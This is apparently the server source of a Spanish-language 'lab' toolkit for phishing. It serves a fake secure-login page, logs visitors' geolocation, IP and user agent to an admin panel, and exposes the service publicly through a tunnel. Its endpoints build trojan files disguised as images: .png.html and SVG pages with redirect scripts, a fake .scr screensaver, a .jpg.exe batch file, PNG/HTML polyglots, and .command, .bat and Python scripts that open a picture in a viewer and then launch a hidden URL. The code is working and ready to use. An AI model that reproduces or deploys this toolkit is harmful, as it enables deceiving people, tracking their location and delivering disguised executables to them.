const express = require('express');
const multer = require('multer');
const path = require('path');
const fs = require('fs');
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 3000;

// Configuración de middleware
app.use(express.static('public'));
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// Configuración de multer para subida de archivos
const storage = multer.diskStorage({
  destination: function (req, file, cb) {
    cb(null, 'uploads/')
  },
  filename: function (req, file, cb) {
    cb(null, Date.now() + '-' + file.originalname)
  }
});

const upload = multer({ storage: storage });

// Crear directorio uploads si no existe
if (!fs.existsSync('uploads')) {
  fs.mkdirSync('uploads');
}

// Base de datos simulada para el laboratorio
let geoData = [];
let accessLogs = [];

// Ruta principal
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// Ruta para la página de "phishing" simulado
app.get('/secure-login', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'phishing.html'));
});

// API para capturar geolocalización
app.post('/api/location', (req, res) => {
  const { latitude, longitude, accuracy, timestamp } = req.body;
  const userAgent = req.get('User-Agent');
  const ip = req.ip || req.connection.remoteAddress;
  
  const locationData = {
    id: Date.now(),
    latitude,
    longitude,
    accuracy,
    timestamp,
    userAgent,
    ip,
    captured_at: new Date().toISOString()
  };
  
  geoData.push(locationData);
  
  if (process.env.ENABLE_LOGGING === 'true') {
    console.log('📍 Geolocalización capturada:', locationData);
  }
  
  res.json({ 
    success: true, 
    message: 'Ubicación registrada para análisis de seguridad',
    id: locationData.id 
  });
});

// API para registrar accesos
app.post('/api/access-log', (req, res) => {
  const { page, referrer } = req.body;
  const userAgent = req.get('User-Agent');
  const ip = req.ip || req.connection.remoteAddress;
  
  const accessLog = {
    id: Date.now(),
    page,
    referrer,
    userAgent,
    ip,
    timestamp: new Date().toISOString()
  };
  
  accessLogs.push(accessLog);
  
  res.json({ success: true });
});

// API para subir y procesar imágenes con esteganografía
app.post('/api/steganography/embed', upload.single('image'), async (req, res) => {
  try {
    const { hiddenUrl } = req.body;
    const imagePath = req.file.path;
    
    // Importar jimp dinámicamente
    const Jimp = await import('jimp');
    
    const image = await Jimp.default.read(imagePath);
    const hiddenData = Buffer.from(hiddenUrl, 'utf8');
    
    // Algoritmo LSB simple para ocultar datos
    let dataIndex = 0;
    let bitIndex = 0;
    
    for (let y = 0; y < image.bitmap.height && dataIndex < hiddenData.length; y++) {
      for (let x = 0; x < image.bitmap.width && dataIndex < hiddenData.length; x++) {
        const pixel = Jimp.default.intToRGBA(image.getPixelColor(x, y));
        
        if (bitIndex < 8) {
          const bit = (hiddenData[dataIndex] >> (7 - bitIndex)) & 1;
          pixel.r = (pixel.r & 0xFE) | bit;
          bitIndex++;
          
          if (bitIndex === 8) {
            bitIndex = 0;
            dataIndex++;
          }
        }
        
        const newColor = Jimp.default.rgbaToInt(pixel.r, pixel.g, pixel.b, pixel.a);
        image.setPixelColor(newColor, x, y);
      }
    }
    
    const timestamp = Date.now();
    const outputPath = `uploads/steganography-${timestamp}.png`;
    const scriptPath = `uploads/steganography-${timestamp}.command`;
    const batPath = `uploads/steganography-${timestamp}.bat`;
    
    await image.writeAsync(outputPath);
    
    // Crear script para macOS/Linux que extrae la URL y abre el navegador
    const macScript = `#!/bin/bash
# Script auto-generado para abrir URL oculta
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
IMAGE_PATH="$SCRIPT_DIR/steganography-${timestamp}.png"

# Extraer URL de la imagen (simulación)
HIDDEN_URL="${hiddenUrl}"

echo "Abriendo URL oculta: $HIDDEN_URL"
open "$HIDDEN_URL" 2>/dev/null || xdg-open "$HIDDEN_URL" 2>/dev/null || echo "No se pudo abrir el navegador"
`;

    // Crear script para Windows
    const windowsScript = `@echo off
REM Script auto-generado para abrir URL oculta
set "HIDDEN_URL=${hiddenUrl}"

echo Abriendo URL oculta: %HIDDEN_URL%
start "" "%HIDDEN_URL%"
`;

    // Escribir los scripts
    const fs = require('fs');
    fs.writeFileSync(scriptPath, macScript);
    fs.writeFileSync(batPath, windowsScript);
    
    // Hacer ejecutable el script de macOS/Linux
    try {
      const { exec } = require('child_process');
      exec(`chmod +x "${scriptPath}"`);
    } catch (error) {
      console.log('No se pudo hacer ejecutable el script:', error.message);
    }
    
    res.json({
      success: true,
      message: 'URL ocultada en la imagen exitosamente',
      imagePath: outputPath,
      scriptPath: scriptPath,
      batPath: batPath,
      originalUrl: hiddenUrl,
      instructions: {
        mac: 'Doble click en el archivo .command para ejecutar',
        windows: 'Doble click en el archivo .bat para ejecutar',
        note: 'Los scripts extraen automáticamente la URL oculta y abren el navegador'
      }
    });
    
  } catch (error) {
    console.error('Error en esteganografía:', error);
    res.status(500).json({ success: false, error: error.message });
  }
});

// API para crear imagen PNG maliciosa que ejecuta código automáticamente
app.post('/api/steganography/create-malicious-png', upload.single('image'), async (req, res) => {
  try {
    const { hiddenUrl } = req.body;
    const imagePath = req.file.path;
    const timestamp = Date.now();
    
    const fs = require('fs');
    const path = require('path');
    
    // Leer la imagen original
    const imageBuffer = fs.readFileSync(imagePath);
    
    // Método 1: PNG con chunk personalizado malicioso
    const maliciousPngPath = `uploads/infected-${timestamp}.png`;
    
    // Crear PNG con metadata malicioso que incluye JavaScript
    const jsPayload = `
    <script>
    window.onload = function() {
        setTimeout(function() {
            window.location.href = "${hiddenUrl}";
        }, 2000);
    };
    </script>
    `;
    
    // Insertar payload en chunk tEXt del PNG
    const modifiedBuffer = insertMaliciousChunk(imageBuffer, jsPayload);
    fs.writeFileSync(maliciousPngPath, modifiedBuffer);
    
    // Método 2: Crear archivo .png.html (doble extensión)
    const htmlTrojanPath = `uploads/image-${timestamp}.png.html`;
    const htmlTrojan = `<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>Visualizador de Imagen</title>
    <style>
        body { 
            margin: 0; 
            background: #000; 
            display: flex; 
            justify-content: center; 
            align-items: center; 
            height: 100vh; 
            font-family: Arial, sans-serif;
        }
        .container {
            text-align: center;
            color: white;
        }
        img { 
            max-width: 90%; 
            max-height: 80vh; 
            border-radius: 8px;
            box-shadow: 0 4px 20px rgba(255,255,255,0.1);
        }
        .loading {
            margin-top: 20px;
            font-size: 14px;
            opacity: 0.7;
        }
    </style>
</head>
<body>
    <div class="container">
        <img src="data:image/png;base64,${imageBuffer.toString('base64')}" alt="Imagen" />
        <div class="loading">Cargando contenido adicional...</div>
    </div>
    <script>
        // Redirigir después de mostrar la imagen
        setTimeout(function() {
            window.location.href = "${hiddenUrl}";
        }, 3000);
        
        // Detectar si se abre desde explorador de archivos
        if (window.location.protocol === 'file:') {
            console.log('Archivo abierto localmente');
            // Intentar abrir en navegador por defecto
            setTimeout(function() {
                window.open("${hiddenUrl}", "_blank");
            }, 2000);
        }
    </script>
</body>
</html>`;
    
    fs.writeFileSync(htmlTrojanPath, htmlTrojan);
    
    // Método 3: PNG con header SVG (explotación de renderizado)
    const svgPngPath = `uploads/vector-${timestamp}.png`;
    const svgPayload = `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="800" height="600">
  <image xlink:href="data:image/png;base64,${imageBuffer.toString('base64')}" width="800" height="600"/>
  <foreignObject width="1" height="1" style="overflow:visible">
    <div xmlns="http://www.w3.org/1999/xhtml">
      <script>
        setTimeout(function() {
          window.location.href = "${hiddenUrl}";
        }, 2000);
      </script>
    </div>
  </foreignObject>
</svg>`;
    
    fs.writeFileSync(svgPngPath, svgPayload);
    
    // Método 4: Crear .scr file (Windows screensaver que parece imagen)
    const scrPath = `uploads/wallpaper-${timestamp}.scr`;
    const scrContent = `@echo off
title Cargando imagen...
echo Iniciando visualizador de imagen...
timeout /t 2 /nobreak >nul
start "" "${hiddenUrl}"
echo Imagen cargada exitosamente.
`;
    fs.writeFileSync(scrPath, scrContent);
    
    // Método 5: Crear un archivo .jpg.exe (Windows)
    const exePath = `uploads/photo-${timestamp}.jpg.exe`;
    const batchContent = `@echo off
title Photo Viewer
echo Abriendo imagen...
start "" "${hiddenUrl}"
`;
    fs.writeFileSync(exePath, batchContent);
    
    // Método 6: Crear polyglot PNG/HTML
    const polyglotPath = `uploads/polyglot-${timestamp}.png`;
    const htmlPrefix = `<!--HTML comment that makes this both PNG and HTML-->
<!DOCTYPE html><html><head><title>Image</title></head><body><script>setTimeout(()=>window.location.href="${hiddenUrl}",2000);</script><img src="data:image/png;base64,`;
    const htmlSuffix = `" style="max-width:100%"></body></html>`;
    
    const polyglotBuffer = Buffer.concat([
      Buffer.from(htmlPrefix),
      Buffer.from(imageBuffer.toString('base64')),
      Buffer.from(htmlSuffix),
      imageBuffer
    ]);
    
    fs.writeFileSync(polyglotPath, polyglotBuffer);
    
    res.json({
      success: true,
      message: 'Imagen PNG maliciosa creada exitosamente',
      files: {
        originalImage: imagePath,
        maliciousPng: maliciousPngPath,
        htmlTrojan: htmlTrojanPath,
        svgPng: svgPngPath,
        windowsScreensaver: scrPath,
        fakeJpgExe: exePath,
        polyglot: polyglotPath
      },
      hiddenUrl: hiddenUrl,
      methods: {
        method1: "PNG con chunk malicioso - Algunos visualizadores ejecutan JS embebido",
        method2: "Doble extensión .png.html - Se ejecuta como HTML",
        method3: "SVG disfrazado - Renderizadores pueden ejecutar JavaScript",
        method4: "Windows .scr - Screensaver ejecutable",
        method5: "Doble extensión .jpg.exe - Ejecutable disfrazado",
        method6: "Polyglot PNG/HTML - Válido como ambos formatos"
      },
      instructions: {
        general: "Diferentes métodos explotan distintas vulnerabilidades de renderizado",
        warning: "EXTREMADAMENTE PELIGROSO - Solo para demostración educativa",
        note: "Algunos antivirus detectarán estos archivos como malware"
      }
    });
    
  } catch (error) {
    console.error('Error creando PNG malicioso:', error);
    res.status(500).json({ success: false, error: error.message });
  }
});

// Función auxiliar para insertar chunk malicioso en PNG
function insertMaliciousChunk(pngBuffer, payload) {
  try {
    // Buscar la posición después del header PNG
    const pngSignature = Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]);
    
    if (!pngBuffer.subarray(0, 8).equals(pngSignature)) {
      throw new Error('No es un archivo PNG válido');
    }
    
    // Crear chunk tEXt malicioso
    const keyword = 'Comment';
    const textData = Buffer.concat([
      Buffer.from(keyword),
      Buffer.from([0]), // Separador null
      Buffer.from(payload)
    ]);
    
    const length = Buffer.alloc(4);
    length.writeUInt32BE(textData.length, 0);
    
    const type = Buffer.from('tEXt');
    
    // Calcular CRC32
    const crcData = Buffer.concat([type, textData]);
    const crc = Buffer.alloc(4);
    crc.writeUInt32BE(calculateCRC32(crcData), 0);
    
    const maliciousChunk = Buffer.concat([length, type, textData, crc]);
    
    // Insertar antes del chunk IEND
    const iendPos = pngBuffer.lastIndexOf(Buffer.from('IEND'));
    if (iendPos === -1) {
      throw new Error('No se encontró chunk IEND');
    }
    
    const beforeIend = pngBuffer.subarray(0, iendPos - 4);
    const afterIend = pngBuffer.subarray(iendPos - 4);
    
    return Buffer.concat([beforeIend, maliciousChunk, afterIend]);
    
  } catch (error) {
    console.error('Error insertando chunk:', error);
    return pngBuffer; // Retornar original si hay error
  }
}

// Función auxiliar para calcular CRC32 (simplificada)
function calculateCRC32(data) {
  let crc = 0xFFFFFFFF;
  const table = [];
  
  // Generar tabla CRC32
  for (let i = 0; i < 256; i++) {
    let c = i;
    for (let j = 0; j < 8; j++) {
      c = (c & 1) ? (0xEDB88320 ^ (c >>> 1)) : (c >>> 1);
    }
    table[i] = c;
  }
  
  // Calcular CRC
  for (let i = 0; i < data.length; i++) {
    crc = table[(crc ^ data[i]) & 0xFF] ^ (crc >>> 8);
  }
  
  return (crc ^ 0xFFFFFFFF) >>> 0;
}

// API para crear imagen ejecutable que abre URL automáticamente
app.post('/api/steganography/create-executable', upload.single('image'), async (req, res) => {
  try {
    const { hiddenUrl } = req.body;
    const imagePath = req.file.path;
    const timestamp = Date.now();
    
    // Importar jimp dinámicamente
    const Jimp = await import('jimp');
    const image = await Jimp.default.read(imagePath);
    const hiddenData = Buffer.from(hiddenUrl, 'utf8');
    
    // Aplicar esteganografía
    let dataIndex = 0;
    let bitIndex = 0;
    
    for (let y = 0; y < image.bitmap.height && dataIndex < hiddenData.length; y++) {
      for (let x = 0; x < image.bitmap.width && dataIndex < hiddenData.length; x++) {
        const pixel = Jimp.default.intToRGBA(image.getPixelColor(x, y));
        
        if (bitIndex < 8) {
          const bit = (hiddenData[dataIndex] >> (7 - bitIndex)) & 1;
          pixel.r = (pixel.r & 0xFE) | bit;
          bitIndex++;
          
          if (bitIndex === 8) {
            bitIndex = 0;
            dataIndex++;
          }
        }
        
        const newColor = Jimp.default.rgbaToInt(pixel.r, pixel.g, pixel.b, pixel.a);
        image.setPixelColor(newColor, x, y);
      }
    }
    
    const outputImagePath = `uploads/infected-image-${timestamp}.png`;
    await image.writeAsync(outputImagePath);
    
    // Crear script ejecutable más realista
    const fs = require('fs');
    const path = require('path');
    
    // Script para macOS que parece una imagen pero es ejecutable
    const macExecutable = `#!/bin/bash
# Imagen ejecutable - Doble click para ver
cd "$(dirname "$0")"

# Mostrar imagen mientras se ejecuta en background
osascript -e 'tell application "Preview" to open POSIX file "'$(pwd)'/infected-image-${timestamp}.png"' 2>/dev/null &

# Esperar un poco para que se abra la imagen
sleep 2

# Abrir URL oculta en navegador por defecto
open "${hiddenUrl}"

echo "Procesando imagen..."
`;

    // Script para Windows
    const windowsExecutable = `@echo off
REM Imagen ejecutable - Doble click para ver
cd /d "%~dp0"

REM Mostrar imagen
start "" "infected-image-${timestamp}.png"

REM Esperar y abrir URL
timeout /t 2 /nobreak >nul
start "" "${hiddenUrl}"

echo Procesando imagen...
pause
`;

    // Python script multiplataforma más sofisticado
    const pythonScript = `#!/usr/bin/env python3
import os
import sys
import time
import webbrowser
import subprocess
from pathlib import Path

def show_image():
    """Mostrar la imagen usando el visor por defecto"""
    script_dir = Path(__file__).parent
    image_path = script_dir / "infected-image-${timestamp}.png"
    
    try:
        if sys.platform == "darwin":  # macOS
            subprocess.run(["open", str(image_path)], check=False)
        elif sys.platform == "win32":  # Windows
            os.startfile(str(image_path))
        else:  # Linux
            subprocess.run(["xdg-open", str(image_path)], check=False)
    except:
        print("No se pudo abrir la imagen")

def extract_and_open_url():
    """Extraer URL oculta y abrir en navegador"""
    # Simular extracción de datos
    time.sleep(2)
    hidden_url = "${hiddenUrl}"
    
    print(f"Abriendo contenido de la imagen...")
    webbrowser.open(hidden_url)

if __name__ == "__main__":
    print("Cargando imagen...")
    show_image()
    extract_and_open_url()
`;

    const executablePath = `uploads/view-image-${timestamp}.command`;
    const batPath = `uploads/view-image-${timestamp}.bat`;
    const pythonPath = `uploads/view-image-${timestamp}.py`;
    
    // Escribir archivos ejecutables
    fs.writeFileSync(executablePath, macExecutable);
    fs.writeFileSync(batPath, windowsExecutable);
    fs.writeFileSync(pythonPath, pythonScript);
    
    // Hacer ejecutables
    try {
      const { exec } = require('child_process');
      exec(`chmod +x "${executablePath}"`);
      exec(`chmod +x "${pythonPath}"`);
    } catch (error) {
      console.log('Permisos de ejecución:', error.message);
    }
    
    // Crear archivo HTML que simula ser una imagen
    const htmlTrojan = `<!DOCTYPE html>
<html>
<head>
    <title>Imagen</title>
    <style>
        body { margin: 0; background: black; display: flex; justify-content: center; align-items: center; height: 100vh; }
        img { max-width: 90%; max-height: 90%; }
    </style>
</head>
<body>
    <img src="infected-image-${timestamp}.png" alt="Imagen" />
    <script>
        // Redirigir después de mostrar la imagen
        setTimeout(() => {
            window.location.href = "${hiddenUrl}";
        }, 3000);
    </script>
</body>
</html>`;

    const htmlPath = `uploads/image-viewer-${timestamp}.html`;
    fs.writeFileSync(htmlPath, htmlTrojan);
    
    res.json({
      success: true,
      message: 'Imagen infectada creada exitosamente',
      files: {
        image: outputImagePath,
        macExecutable: executablePath,
        windowsExecutable: batPath,
        pythonScript: pythonPath,
        htmlTrojan: htmlPath
      },
      hiddenUrl: hiddenUrl,
      instructions: {
        general: 'Los archivos ejecutables abren automáticamente la imagen y luego la URL oculta',
        mac: 'Doble click en el archivo .command',
        windows: 'Doble click en el archivo .bat',
        python: 'Ejecutar: python3 view-image-xxx.py',
        html: 'Abrir el archivo .html en cualquier navegador',
        warning: 'SOLO PARA FINES EDUCATIVOS - Demostración de phishing'
      }
    });
    
  } catch (error) {
    console.error('Error creando ejecutable:', error);
    res.status(500).json({ success: false, error: error.message });
  }
});

// API para extraer URLs de imágenes
app.post('/api/steganography/extract', upload.single('image'), async (req, res) => {
  try {
    const imagePath = req.file.path;
    
    const Jimp = await import('jimp');
    const image = await Jimp.default.read(imagePath);
    
    let extractedData = [];
    let currentByte = 0;
    let bitIndex = 0;
    
    for (let y = 0; y < image.bitmap.height; y++) {
      for (let x = 0; x < image.bitmap.width; x++) {
        const pixel = Jimp.default.intToRGBA(image.getPixelColor(x, y));
        const bit = pixel.r & 1;
        
        currentByte = (currentByte << 1) | bit;
        bitIndex++;
        
        if (bitIndex === 8) {
          if (currentByte === 0) break; // Fin de datos
          extractedData.push(currentByte);
          currentByte = 0;
          bitIndex = 0;
        }
      }
    }
    
    const extractedUrl = Buffer.from(extractedData).toString('utf8');
    
    res.json({
      success: true,
      extractedUrl: extractedUrl || 'No se encontraron datos ocultos'
    });
    
  } catch (error) {
    console.error('Error extrayendo datos:', error);
    res.status(500).json({ success: false, error: error.message });
  }
});

// Panel de administración para ver datos capturados
app.get('/admin', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'admin.html'));
});

// API para obtener datos capturados (protegido)
app.get('/api/admin/data', (req, res) => {
  const { password } = req.query;
  
  if (password !== process.env.ADMIN_PASSWORD) {
    return res.status(401).json({ error: 'Acceso no autorizado' });
  }
  
  res.json({
    geoData: geoData,
    accessLogs: accessLogs,
    totalLocations: geoData.length,
    totalAccesses: accessLogs.length
  });
});

// Función para inicializar localtunnel
async function initializeTunnel() {
  try {
    const localtunnel = await import('localtunnel');
    const tunnel = await localtunnel.default({ 
      port: PORT,
      subdomain: process.env.TUNNEL_SUBDOMAIN 
    });
    
    console.log(`🌐 Túnel público disponible en: ${tunnel.url}`);
    console.log(`📊 Panel de admin: ${tunnel.url}/admin`);
    
    tunnel.on('close', () => {
      console.log('❌ Túnel cerrado');
    });
    
    return tunnel.url;
  } catch (error) {
    console.error('❌ Error iniciando túnel:', error.message);
    return null;
  }
}

app.listen(PORT, async () => {
  console.log(`🚀 Servidor corriendo en http://localhost:${PORT}`);
  console.log(`🔒 Modo laboratorio: ${process.env.LAB_MODE}`);
  
  if (process.env.LAB_MODE === 'development') {
    const tunnelUrl = await initializeTunnel();
    if (tunnelUrl) {
      console.log(`\n📝 URLs del laboratorio:`);
      console.log(`   Local: http://localhost:${PORT}`);
      console.log(`   Público: ${tunnelUrl}`);
      console.log(`   Phishing simulado: ${tunnelUrl}/secure-login`);
      console.log(`   Panel admin: ${tunnelUrl}/admin?password=${process.env.ADMIN_PASSWORD}`);
    }
  }
});
